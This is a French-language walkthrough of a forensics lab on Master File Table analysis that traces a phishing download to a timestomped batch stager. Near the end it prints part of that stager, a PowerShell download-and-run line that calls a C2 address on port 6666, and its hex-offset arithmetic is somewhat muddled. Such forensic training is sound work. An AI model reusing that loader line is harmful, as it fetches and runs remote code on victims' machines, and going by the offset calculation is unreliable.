Dans ce tutoriel Sherlock, vous découvrirez l'analyse forensique des MFT (Master File Table). Vous vous familiariserez avec les outils et méthodologies couramment utilisés pour analyser les artefacts MFT et identifier les activités malveillantes. Au cours de cette analyse, vous utiliserez l'outil MFTECmd pour analyser le fichier MFT fourni, TimeLine Explorer pour ouvrir et analyser les résultats de l'analyse, et un éditeur hexadécimal pour récupérer le contenu des fichiers extraits de la MFT.
Dans le cas de ce lab, un fichier $MFT nous est fournie. 
# Task1:Simon Stark was targeted by attackers on February 13. He downloaded a ZIP file from a link received in an email. What was the name of the ZIP file he downloaded from the link?
Nous allons ouvrir le fichier avec mftexplorer, chercher tous les fihiers téléchargé le 13 Fevrier et qui paraisse suspect. 
Nous savons chaque fichier sur le NTFS a une une entrée MACB (Modified,Accessed,Changed,Born) issus des attributs $FN($FILE_NAME) et $SI($STANDARD_INFORMATION. Il est question ici de corréler ces deux à la date du 13 Fervrier. 
D'abord, nous allons extraire le fichier en CVS afin de l'analyser avec TimelineExplorer
![](images/BMT-2026-09-18.png)
En filtrant le creatde0x10 sur le 13 Fervrier et en filtrant suivant l'extension zip, on trouve un fichier du nom de <span style="color:rgb(255, 255, 0)">Stage-20240213T093324Z-001.zip</span>
![](images/BMT-2026-09-18-1.png)
La valeur Stage-20240213T093324Z-001.zip:Zone.Identifier certifie que le fichier d'un mail ou un navigateur. 
Nous pouvons avoir la même chose aussi en chercher dans le dossier téléchargements de Simon et voir le fichier zip téléchargé à cette date. 
![](images/BMT-2026-09-18-2.png)
Nous voyons q'il s'agit bien du fichier. 
# Task2: Examine the Zone Identifier contents for the initially downloaded ZIP file. This field reveals the HostUrl from where the file was downloaded, serving as a valuable Indicator of Compromise (IOC) in our investigation/analysis. What is the full Host URL from where this ZIP file was downloaded?
![](images/BMT-2026-09-18-3.png)
Oui le ZoneID=3 signifie internet Zone, et le la source de téléchargement est le https://storage.googleapis.com/drive-bulk-export-anonymous/20240213T093324.039Z/4133399871716478688/a40aecd0-1cf3-4f88-b55a-e188d5c1c04f/1/c277a8b4-afa9-4d34-b8ca-e1eb5e5f983c?authuser
# Task3:What is the full path and name of the malicious file that executed malicious code and connected to a C2 server?
Le but ici est de trouver le fichier qui a été créer dans la même tranche d'horaire.
![](images/BMT-2026-09-18-4.png)
Il s'agit donc tu fichier invoice.bat. D'abord nous avons filtré le nom Stage dans le dossier parents. 
![](images/BMT-2026-09-18-5.png)
Nous pouvons déjà remarquer une différence entre le Created0x10 et Created0x30 (signe d'un timestomping). 

# Task4:Analyze the $Created0x30 timestamp for the previously identified file. When was this file created on disk?
On peut donc voir que le fichier a été crée réellement le 2024-02-13 16:38:39
Comme le montre aussi l'image suivante dans la section File_name. 
![](images/BMT-2026-09-18-6.png)
# Task5:Finding the hex offset of an MFT record is beneficial in many investigative scenarios. Find the hex offset of the stager file from Question 3.
![](images/BMT-2026-09-18-7.png)
Le numéro d'entrée du fichier .bat est le 23436. 
<span style="color:rgb(255, 255, 0)">Offsset  = Entry<i>Number x Taille</i>entry</span>
Validons la taille standard qui est de 1024. 
![](images/BMT-2026-09-18-8.png)
En ouvrant le fichier $MFT avec HxD et en cherchant 46 49 4C 45 en hexadecimal ce qui correspond à la valeur File, on tombe sur l'offet 016E3400 qui convertit en décimal donne 23999488. En divisant ce nombre par 1024, cela donne 23337(Exac, sans reste) Alors 
offset=23436 x 1024 = 23998464 (decimal)
![](images/BMT-2026-09-18-9.png)
Le résultat attendu est donc le **16E3000**
# Task 6
Chaque enregistrement MFT a une taille de 1024 octets. Si un fichier sur le disque a une taille inférieure à 1024 octets, il peut être stocké directement dans la MFT. On parle alors de fichiers résidents de la MFT. Lors d'une investigation du système de fichiers Windows, il est crucial de rechercher tout fichier malveillant ou suspect susceptible d'être résident dans la MFT. Cela permet de localiser le contenu des fichiers ou scripts malveillants. Identifiez le contenu du programme malveillant mentionné à la question 3 et indiquez l'adresse IP et le port du serveur de commande et de contrôle (C2).
Ci dessus nous avons un le décallage hexadécimal du fichier.bat, en cherchant l'offset dans HxD, 
![](images/BMT-2026-09-18-11.png)
il s'agit d'un fichier, en localisant l'attribut Data à la séquence **80**, nous voyons qu'il s'agit bien d'un fichier. 
Le script lance @echo off
start /b powershell.exe -nol -w 1 -nop -ep bypass "(New-Object Net.WebClient).Proxy.Credentials=Net.CredentialCache]::DefaultNetworkCredentials;iwr(' http://43.204.110.203:6666/download/powershell/O   
![](images/BMT-2026-09-18-10.png)
